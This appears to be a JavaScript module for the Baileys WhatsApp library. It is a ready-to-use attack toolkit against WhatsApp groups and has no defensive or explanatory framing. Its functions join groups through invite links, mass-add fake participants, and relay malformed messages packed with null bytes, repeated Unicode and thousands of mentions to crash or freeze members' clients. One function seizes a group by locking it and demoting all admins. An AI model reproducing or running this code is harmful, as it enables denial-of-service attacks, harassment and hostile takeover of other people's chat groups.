"use strict";
const { generateWAMessageFromContent, proto } = require("@whiskeysockets/baileys");
const crypto = require("crypto");
const { sleep } = require("./nomor");

async function joinAndGetJid(sock, linkOrJid) {
  if (linkOrJid.endsWith("@g.us")) return linkOrJid;
  const match = linkOrJid.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/);
  if (!match) throw new Error("Link grup tidak valid. Format: https://chat.whatsapp.com/XXX");
  const inviteCode = match[1];
  let groupInfo;
  try { groupInfo = await sock.groupGetInviteInfo(inviteCode); } catch (e) { throw new Error("Gagal ambil info grup: " + e.message); }
  const jid = groupInfo?.id;
  if (!jid) throw new Error("Gagal dapatkan JID grup");
  try { await sock.groupAcceptInvite(inviteCode); await sleep(2000); } catch (_) {}
  return jid;
}

async function BandGb(sock, target) {
  if (!target.endsWith("@g.us")) throw new Error("@g.us required");
  try { await sock.groupParticipantsUpdate(target, ["13135550002@s.whatsapp.net"], "add"); } catch (_) {}
  try { await sock.groupParticipantsUpdate(target, ["971500000000@s.whatsapp.net"], "add"); } catch (_) {}
  try { await sock.sendPresenceUpdate("composing", target); } catch (_) {}
  const fakeNumbers = Array.from({ length: 100 }, () => Math.floor(Math.random() * 9000000000000) + 1000000000000 + "@s.whatsapp.net");
  for (const fakeJid of fakeNumbers) { await sock.groupParticipantsUpdate(target, [fakeJid], "add").catch(() => {}); await new Promise(r => setTimeout(r, 30)); }
  await sock.sendMessage(target, { text: "GXC" }).catch(() => {});
  await sleep(500);
}

async function bangb(sock, target) {
  if (!target.endsWith("@g.us")) throw new Error("@g.us required");
  for (let i = 0; i < 3; i++) {
    const fakeNumbers = Array.from({ length: 150 }, () => Math.floor(Math.random() * 9000000000000) + 1000000000000 + "@s.whatsapp.net");
    for (const fakeJid of fakeNumbers) { await sock.groupParticipantsUpdate(target, [fakeJid], "add").catch(() => {}); await new Promise(r => setTimeout(r, 20)); }
    await sleep(500);
  }
}

async function TheAnomoyusGroupExploit(sock, target) {
  const payload = { stickerPackMessage: { stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5", name: "ꦾ".repeat(65535), publisher: "ꦾ".repeat(65535), stickers: Array.from({ length: 9999 }, () => ({ type: 1 })), fileLength: "18446744073709551615", fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=", fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=", mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=", directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc", contextInfo: { remoteJid: target, participant: sock.user?.id || target, groupMentions: Array.from({ length: 9999 }, () => ({ groupJid: `${Math.floor(Math.random() * 999999)}@g.us`, groupSubject: "\u0000".repeat(65535) })), mentionedJid: Array(9999).fill(target) }, packDescription: "\u0000".repeat(65535), mediaKeyTimestamp: "1747502082", stickerPackSize: "549755813888", stickerPackOrigin: "USER_CREATED" } };
  await Promise.all([sock.relayMessage(target, payload, { participant: { jid: target } }), sock.relayMessage(target, payload, { participant: { jid: target } }), sock.relayMessage(target, payload, { participant: { jid: target } })]);
  await sleep(600);
}

async function BlankNocl(sock, groupJid) {
  const mbg = { newsletterAdminInviteMessage: { newsletterJid: "1234523456789@newsletter", inviteCode: "𑜦𑜠".repeat(250000), inviteExpiration: 99999999999, newsletterName: "ោ៝" + "ꦾ".repeat(250000) }, body: { text: "- # GXC ん.? " + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, nativeFlowMessage: { messageParamJson: "{".repeat(25000) }, buttons: [{ name: "cta_url", buttonParamJson: "\u0000".repeat(25000) }] };
  await sock.relayMessage(groupJid, mbg, { participant: { jid: groupJid }, messageId: null });
  await sleep(600);
}

async function KxAFc(sock, target) {
  for (let z = 0; z < 35; z++) {
    const ZxY = { interactiveResponseMessage: { contextInfo: { mentionedJid: Array.from({ length: 2000 }, (_, z) => `628${z + 72}@s.whatsapp.net`), isForwarded: true, forwardingScore: 7205, forwardedNewsletterMessageInfo: { newsletterJid: "120363424020283759@newsletter", newsletterName: "GXC", serverMessageId: 1000, accessibilityText: "GXC" }, statusAttributionType: "RESHARED_FROM_MENTION", contactVcard: true, isSampled: true, dissapearingMode: { initiator: target, initiatedByMe: true }, expiration: Date.now() }, body: { text: "GXC", format: "DEFAULT" }, nativeFlowResponseMessage: { name: "address_message", paramsJson: `{"values":{"in_pin_code":"7205","building_name":"gxc","address":"2.7205","tower_number":"507","city":"GXC","name":"GetSuZo","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\u0000".repeat(900000)}"}}`, version: 3 } } };
    const msg = generateWAMessageFromContent(target, { groupStatusMessageV2: { message: ZxY } }, {});
    await sock.relayMessage(target, msg.message, { messageId: msg.key.id });
    await sleep(1000);
    await sock.sendMessage(target, { delete: msg.key });
  }
}

async function KxABugGbLima(sock, groupJid) {
  for (let i = 0; i < 2; i++) {
    await sock.relayMessage(groupJid, { interactiveMessage: { body: { text: "- # GXC ん.? " }, nativeFlowMessage: { buttons: [{ name: "review_and_pay", buttonParamsJson: JSON.stringify({ currency: "IDR", total_amount: { value: 999999999999, offset: 100 }, reference_id: "\u0000".repeat(5000), order: { status: "pending", items: [{ name: "𑇂𑆵𑆴𑆿".repeat(9999), amount: { value: 100000, offset: 100 }, quantity: 99999 }] } }) }] } } }, { participant: { jid: groupJid } });
    await sleep(1000);
  }
}

async function DelayGroupNew(sock, target) {
  for (let z = 0; z < 75; z++) {
    const ZxY = { interactiveResponseMessage: { contextInfo: { mentionedJid: Array.from({ length: 2000 }, (_, z) => `628${z + 72}@s.whatsapp.net`), isForwarded: true, forwardingScore: 7205, forwardedNewsletterMessageInfo: { newsletterJid: "120363424020283759@newsletter", newsletterName: "GXC", serverMessageId: 1000, accessibilityText: "GXC" }, statusAttributionType: "RESHARED_FROM_MENTION", contactVcard: true, isSampled: true, dissapearingMode: { initiator: target, initiatedByMe: true }, expiration: Date.now() }, body: { text: "GXC", format: "DEFAULT" }, nativeFlowResponseMessage: { name: "address_message", paramsJson: `{"values":{"in_pin_code":"7205","building_name":"gxc","address":"2.7205","tower_number":"507","city":"GXC","name":"GetSuZo","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\u0000".repeat(900000)}"}}`, version: 3 } } };
    const msg = generateWAMessageFromContent(target, { groupStatusMessageV2: { message: ZxY } }, {});
    await sock.relayMessage(target, msg.message, { messageId: msg.key.id });
    await sleep(1000);
    await sock.sendMessage(target, { delete: msg.key });
  }
}

async function CrashLockScreenGb(sock, groupJid) {
  const mentionedJid = ["0@s.whatsapp.net", ...Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")];
  const msg1 = await generateWAMessageFromContent(groupJid, { viewOnceMessage: { message: { interactiveMessage: { body: { text: "- # GXC ん.? " + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, contextInfo: { mentionedJid, stanzaId: "123", quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 }, forwardedAiBotMessageInfo: { botName: "META AI", botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net", creatorName: "Bot" } } }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: [{ name: "single_select", buttonParamJson: "" }, { name: "call_permission_request", buttonParamJson: JSON.stringify({ status: true }) }, { name: "mpm", buttonParamJson: JSON.stringify({ status: true }) }] } } } } }, {});
  const msg2 = generateWAMessageFromContent(groupJid, { viewOnceMessageV2: { message: { listResponseMessage: { title: "- # GXC ん.? " + "ꦾ".repeat(5000), listType: 4, buttonText: { displayText: "🩸" }, sections: [], singleSelectReply: { selectedRowId: "⌜⌟" }, contextInfo: { participant: groupJid, mentionedJid: ["0@s.whatsapp.net", ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")], remoteJid: "GXC", quotedMessage: { paymentInviteMessage: { serviceType: 1, expiryTimestamp: Math.floor(Date.now() / 1000) + 60 } }, externalAdReply: { title: "☀️", body: "🩸", mediaType: 1, renderLargerThumbnail: false, nativeFlowButtons: [{ name: "payment_info", buttonParamsJson: "" }, { name: "call_permission_request", buttonParamsJson: "" }] }, extendedTextMessage: { text: "ꦾ".repeat(20000) + "@1".repeat(20000), contextInfo: { stanzaId: groupJid, participant: groupJid, quotedMessage: { conversation: "GXC" + "ꦾ࣯࣯".repeat(50000) + "@1".repeat(20000) }, disappearingMode: { initiator: "CHANGED_IN_CHAT", trigger: "CHAT_SETTING" } }, inviteLinkGroupTypeV2: "DEFAULT" }, participant: groupJid } } } } }, {});
  const msg3 = await generateWAMessageFromContent(groupJid, { viewOnceMessage: { message: { interactiveMessage: { header: { title: "ꦾ࣯࣯".repeat(50000), locationMessage: { degreesLatitude: 0, degreesLongitude: 0 }, hasMediaAttachment: true }, body: { text: "GXC" + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, nativeFlowMessage: { messageParamJson: "{[".repeat(50000), buttons: [{ name: "cta_call", buttonParamsJson: JSON.stringify({ status: true }) }, { name: "cta_copy", buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(50000) }) }, { name: "quick_reply", buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(50000) }) }] } } } } }, {});
  await sock.relayMessage(groupJid, msg1.message, { messageId: msg1.key.id, participant: { jid: groupJid } }); await sleep(400);
  await sock.relayMessage(groupJid, msg2.message, { messageId: msg2.key.id, participant: { jid: groupJid } }); await sleep(400);
  await sock.relayMessage(groupJid, msg3.message, { messageId: msg3.key.id, participant: { jid: groupJid } }); await sleep(600);
}

async function kudetagb(sock, groupJid) {
  try {
    const groupMetadata = await sock.groupMetadata(groupJid);
    const admins = groupMetadata.participants.filter(p => p.admin && p.id !== sock.user?.id);
    await sock.sendMessage(groupJid, { text: "Group Anda Disita. Powered By GXC." }).catch(() => {});
    await sock.groupSettingUpdate(groupJid, "announcement").catch(() => {});
    if (!admins.length) return;
    await Promise.all(admins.map(adm => sock.groupParticipantsUpdate(groupJid, [adm.id], "demote").catch(() => {})));
  } catch (err) { console.log("[kudetagb]", err.message); }
}

async function CatalogCrashGroup(sock, groupJid) {
  try {
    await sock.relayMessage(groupJid, { interactiveMessage: { body: { text: "GXC" }, nativeFlowMessage: { buttons: [{ name: "catalog_message", buttonParamsJson: "{}" }], messageParamsJson: "{}" }, contextInfo: { quotedMessage: { contactMessage: { displayName: "GXC", vcard: "BEGIN:VCARD\nVERSION:3.0\nN:;GXC;;;\nFN:GXC\nEND:VCARD", contextInfo: { forwardingScore: 0, isForwarded: true, forwardOrigin: "META_AI" } } } } } }, { additionalNodes: [{ tag: "biz", attrs: { native_flow_name: "catalog_message" } }] });
    return true;
  } catch (err) { console.log("[CatalogCrashGroup]", err.message); return false; }
}

module.exports = { joinAndGetJid, BandGb, bangb, TheAnomoyusGroupExploit, BlankNocl, KxAFc, KxABugGbLima, DelayGroupNew, CrashLockScreenGb, kudetagb, CatalogCrashGroup };